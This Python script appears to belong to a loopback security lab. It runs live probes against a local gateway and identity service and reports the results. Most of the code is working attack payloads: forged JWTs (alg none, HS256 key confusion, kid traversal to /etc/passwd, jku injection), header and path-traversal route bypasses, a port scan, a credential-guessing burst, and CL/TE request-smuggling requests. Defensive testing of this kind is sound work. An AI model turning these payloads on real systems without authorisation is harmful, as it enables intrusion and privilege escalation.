"""Live exploit probes against the local testbed's published HTTP surfaces.

Covers the attack classes the LLM agent harness did not: JWT forgery, custom
headers, path-normalisation bypasses, docs exposure, port exposure, rate
limiting, Keycloak self-service, and one bounded request-smuggling attempt.

    set -a; source .env; set +a
    .venv/bin/python scripts/attack_surface_probes.py

Writes runs/attack_surface_probes.json and .md. Loopback lab only.
"""
from __future__ import annotations

import base64
import json
import re
import socket
import subprocess
import sys
import time
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import urlparse

import httpx
import jwt
from cryptography.hazmat.primitives import serialization

GATEWAY = "http://127.0.0.1:8080"
ADMIN = "http://127.0.0.1:8081"
CONTRACTOR = {"grant_type": "password", "client_id": "lab-cli",
              "username": "contractor", "password": "synthetic-contractor-2026"}
OUT = Path("runs/attack_surface_probes")


def b64(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def token_get(client):
    response = client.post(f"{GATEWAY}/v1/auth/token", data=CONTRACTOR)
    response.raise_for_status()
    return response.json()["access_token"]


def claims(token):
    payload = token.split(".")[1]
    payload += "=" * (-len(payload) % 4)
    return json.loads(base64.urlsafe_b64decode(payload))


def record(results, name, intent, status, detail, **extra):
    results.append({"probe": name, "intent": intent, "status": status,
                    "detail": detail, **extra})


def probe_headers(client, token, results):
    protected = f"{GATEWAY}/v1/models/latest"
    auth = {"Authorization": f"Bearer {token}"}
    cases = [
        ("method_override", "POST", f"{GATEWAY}/v1/admin/config",
         {"X-HTTP-Method-Override": "PUT", "Content-Type": "application/json"},
         b'{"inference_enabled": false}', "route bypass via method override"),
        ("x_original_url", "GET", f"{GATEWAY}/", {"X-Original-URL": "/v1/admin/config"}, None,
         "route bypass via X-Original-URL"),
        ("x_rewrite_url", "GET", f"{GATEWAY}/", {"X-Rewrite-URL": "/v1/admin/config"}, None,
         "route bypass via X-Rewrite-URL"),
        ("host_spoof_admin", "GET", protected, {"Host": "127.0.0.1:8081"}, None,
         "Host header changes the vhost backend"),
        ("x_forwarded_admin", "GET", protected,
         {"X-Forwarded-Host": "127.0.0.1:8081", "X-Forwarded-Proto": "https"}, None,
         "X-Forwarded-* changes the vhost backend"),
        ("x_forwarded_for", "GET", protected, {"X-Forwarded-For": "127.0.0.1"}, None,
         "X-Forwarded-For changes authorization decisions"),
    ]
    for name, method, url, headers, body, intent in cases:
        response = client.request(method, url, headers={**auth, **headers}, content=body)
        record(results, name, intent, response.status_code,
               response.text[:160].replace("\n", " "))


def probe_paths(results):
    """Raw paths via http.client so the client does not normalise them."""
    import http.client
    token_response = httpx.post(f"{GATEWAY}/v1/auth/token", data=CONTRACTOR, timeout=10)
    token = token_response.json()["access_token"]
    paths = [
        ("trailing_slash", "/v1/admin/config/", "trailing slash reaches the route"),
        ("duplicate_slash", "//v1/admin/config", "duplicate slash confusion"),
        ("inner_duplicate_slash", "/v1//admin/config", "inner duplicate slash"),
        ("dot_segment", "/v1/./admin/config", "single-dot segment"),
        ("encoded_dotdot", "/v1/%2e%2e/admin/config", "percent-encoded traversal"),
        ("double_encoded_dotdot", "/v1/%252e%252e/admin/config", "double-encoded traversal"),
        ("encoded_slash", "/v1/admin%2fconfig", "encoded slash (nginx decodes)"),
        ("upper_case", "/v1/ADMIN/config", "case-insensitive route match"),
        ("semicolon", "/v1/admin/config;", "matrix-parameter confusion"),
        ("dotdot_semicolon", "/v1/admin/config..;/", "Tomcat-style traversal"),
        ("null_byte", "/v1/admin/config%00", "null byte truncation"),
        ("tab", "/v1/admin/config%09", "tab suffix"),
        ("overlong_utf8", "/%c0%ae%c0%ae/v1/admin/config", "overlong UTF-8 traversal"),
        ("mixed_traversal", "/api/../v1/admin/config", "mixed prefix traversal"),
        ("sibling_traversal", "/v1/models/latest/../../admin/config", "sibling traversal"),
        ("maintenance_traversal", "/v1/maintenance/status/../admin/config",
         "allowed-route prefix traversal"),
        ("weight_path", "/model-weights/models/test.onnx", "object-store namespace at the gateway"),
        ("weight_encoded", "/model-weights%2fmodels%2ftest.onnx", "encoded object-store path"),
    ]
    for name, path, intent in paths:
        connection = http.client.HTTPConnection("127.0.0.1", 8080, timeout=5)
        try:
            connection.request("GET", path, headers={"Authorization": f"Bearer {token}"})
            response = connection.getresponse()
            body = response.read(200).decode("utf-8", "replace").replace("\n", " ")
            record(results, name, intent, response.status, body)
        except (OSError, http.client.HTTPException) as exc:
            record(results, name, intent, None, exc.__class__.__name__)
        finally:
            connection.close()


def probe_jwts(client, token, results):
    target = f"{GATEWAY}/v1/models/latest"
    payload = claims(token)
    none_payload = {**payload, "exp": int(time.time()) + 600,
                    "realm_access": {"roles": ["Infrastructure Administrator"]}}

    def send(name, intent, forged):
        response = client.get(target, headers={"Authorization": f"Bearer {forged}"})
        record(results, name, intent, response.status_code, response.text[:160])

    header = b64(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    body = b64(json.dumps(none_payload).encode())
    send("alg_none", "unsigned token with escalated role", f"{header}.{body}.")

    certs = client.get(f"{GATEWAY}/auth/realms/testbed/protocol/openid-connect/certs")
    record(results, "jwks_reachable", "public key discovery is exposed", certs.status_code,
           f"{len(certs.json().get('keys', []))} keys")
    if certs.status_code == 200 and certs.json().get("keys"):
        public = jwt.algorithms.RSAAlgorithm.from_jwk(certs.json()["keys"][0])
        pem = public.public_bytes(serialization.Encoding.PEM,
                                  serialization.PublicFormat.SubjectPublicKeyInfo)
        try:
            hs = jwt.encode(none_payload, pem, algorithm="HS256")
            send("hs256_key_confusion", "HMAC with the public key as the secret", hs)
        except Exception as exc:  # noqa: BLE001
            record(results, "hs256_key_confusion", "HMAC with the public key as the secret",
                   None, exc.__class__.__name__)

    parts = token.split(".")
    tampered = b64(json.dumps(none_payload).encode())
    send("tampered_payload", "role escalation with a stale signature",
         f"{parts[0]}.{tampered}.{parts[2]}")

    header = b64(json.dumps({"alg": "RS256", "kid": "../../../etc/passwd"}).encode())
    send("kid_traversal", "kid path traversal", f"{header}.{body}.{'A' * 342}")
    header = b64(json.dumps({"alg": "RS256", "jku": f"{GATEWAY}/attack.jwks"}).encode())
    send("jku_injection", "remote JWKS via jku", f"{header}.{body}.{'A' * 342}")
    header = b64(json.dumps({"alg": "RS256", "kid": "k" * 8000}).encode())
    try:
        send("oversized_kid", "oversized kid header", f"{header}.{body}.{'A' * 342}")
    except httpx.HTTPError as exc:
        record(results, "oversized_kid", "oversized kid header", None, exc.__class__.__name__)


def probe_surfaces(client, results):
    for name, url, intent in [
        ("api_docs", f"{GATEWAY}/api/docs", "API documentation exposure"),
        ("inference_docs", f"{GATEWAY}/inference/docs", "inference documentation exposure"),
        ("audit_docs", f"{GATEWAY}/audit/docs", "audit documentation exposure"),
        ("api_openapi", f"{GATEWAY}/api/openapi.json", "OpenAPI schema exposure"),
        ("kc_account", f"{ADMIN}/auth/realms/testbed/account", "Keycloak account console"),
        ("kc_registrations", f"{ADMIN}/auth/realms/testbed/protocol/openid-connect/registrations",
         "self-registration endpoint"),
        ("admin_console", f"{ADMIN}/auth/admin/testbed/console", "identity admin console"),
        ("admin_workloads", f"{ADMIN}/workloads/v1/models/latest",
         "workload proxy prefix on the admin origin"),
    ]:
        response = client.get(url)
        record(results, name, intent, response.status_code, response.text[:160].replace("\n", " "))


def lab_published_ports():
    """Host ports published by this compose project, from `docker compose ps`."""
    for command in (["docker-compose", "ps", "--format", "{{.Ports}}"],
                    ["docker", "compose", "ps", "--format", "{{.Ports}}"]):
        try:
            output = subprocess.run(command, capture_output=True, text=True, timeout=15)
        except (OSError, subprocess.SubprocessError):
            continue
        if output.returncode == 0:
            return {int(port) for port in re.findall(r"127\.0\.0\.1:(\d+)->", output.stdout)}
    return set()


def probe_ports(results):
    published = lab_published_ports()
    for port, label in [(8000, "api"), (8081, "admin-gateway (expected)"), (8082, "unused"),
                        (9000, "minio s3"), (9001, "minio console"), (5432, "postgres"),
                        (3000, "grafana")]:
        sock = socket.socket()
        sock.settimeout(1.5)
        try:
            code = sock.connect_ex(("127.0.0.1", port))
        finally:
            sock.close()
        state = "open" if code == 0 else "closed"
        if state == "open" and port not in published:
            detail = "host service on loopback, not published by the lab"
        else:
            detail = "published by the lab" if port in published else ""
        record(results, f"port_{port}", f"{label} on loopback", state, detail,
               lab_published=port in published)


def probe_rate_limit(results):
    from concurrent.futures import ThreadPoolExecutor

    def one(index):
        with httpx.Client(timeout=15) as client:
            return client.post(f"{GATEWAY}/v1/auth/token", data={
                "grant_type": "password", "client_id": "lab-cli",
                "username": "nobody-rate-limit", "password": f"guess-{index}",
            }).status_code

    started = time.monotonic()
    with ThreadPoolExecutor(max_workers=16) as pool:
        statuses = list(pool.map(one, range(60)))
    elapsed = time.monotonic() - started
    record(results, "auth_rate_limit", "concurrent burst of 60 bad grants (16 workers)",
           f"{statuses.count(429)} x 429, {statuses.count(503)} x 503",
           f"{len(statuses) / elapsed:.1f} req/s over {elapsed:.2f}s; "
           f"statuses={statuses}")


def smuggling_attempt(results):
    for name, request in [
        ("cl_te", b"POST /v1/auth/token HTTP/1.1\r\nHost: 127.0.0.1:8080\r\n"
                  b"Content-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n"),
        ("te_cl", b"POST /v1/auth/token HTTP/1.1\r\nHost: 127.0.0.1:8080\r\n"
                  b"Transfer-Encoding: chunked\r\nContent-Length: 4\r\n\r\n0\r\n\r\n"),
    ]:
        sock = socket.socket()
        sock.settimeout(3)
        try:
            sock.connect(("127.0.0.1", 8080))
            sock.sendall(request)
            data = sock.recv(200).decode("iso-8859-1", "replace").split("\r\n")[0]
            record(results, f"smuggling_{name}", "CL/TE desync attempt", data, "")
        except OSError as exc:
            record(results, f"smuggling_{name}", "CL/TE desync attempt", None,
                   exc.__class__.__name__)
        finally:
            sock.close()


def main():
    results = []
    started = datetime.now(timezone.utc).isoformat()
    with httpx.Client(timeout=10, follow_redirects=False) as client:
        token = token_get(client)
        probe_headers(client, token, results)
        probe_jwts(client, token, results)
        probe_surfaces(client, results)
    probe_paths(results)
    probe_ports(results)
    smuggling_attempt(results)
    probe_rate_limit(results)

    blocking = [r for r in results if r["status"] in (200, 201, 202, 204)
                and not r["probe"].startswith(("api_docs", "inference_docs", "audit_docs",
                                               "api_openapi", "jwks_reachable", "kc_account",
                                               "admin_console", "port_8081"))]
    report = {"started_at": started, "targets": [GATEWAY, ADMIN],
              "probes": results, "blocking_successes": blocking}
    OUT.parent.mkdir(parents=True, exist_ok=True)
    OUT.with_suffix(".json").write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")

    lines = ["# Live exploit probes", "",
             f"- Targets: `{GATEWAY}` (workload) and `{ADMIN}` (admin/identity)",
             f"- Probes: {len(results)}",
             f"- Unexpected successes (2xx on a protected route): {len(blocking)}", "",
             "| Probe | Intent | Result |", "|---|---|---|"]
    for row in results:
        detail = str(row["detail"]).replace("|", "\\|")
        lines.append(f"| `{row['probe']}` | {row['intent']} | {row['status']} {detail} |")
    lines += ["", "## Not tested here", "",
              "- IDOR on `/v1/training/jobs/{id}`: needs a second non-contractor account; excluded "
              "with the repository credentials.",
              "- Register/concurrency race: needs a register-capable account.",
              "- Fact-layer poisoning, other manifest fields, advice channel: covered by "
              "`runs/guardrail_field_injection.md` and `docs/FINDINGS_AND_LIMITATIONS.md`.",
              "- RCE/SSRF: no URL-fetch endpoint exists; internal services are not published "
              "(port probe above).",
              ""]
    OUT.with_suffix(".md").write_text("\n".join(lines), encoding="utf-8")
    print(f"wrote {OUT}.json/.md; probes={len(results)} unexpected_success={len(blocking)}")
    for row in blocking:
        print("SUCCESS:", row)


if __name__ == "__main__":
    main()
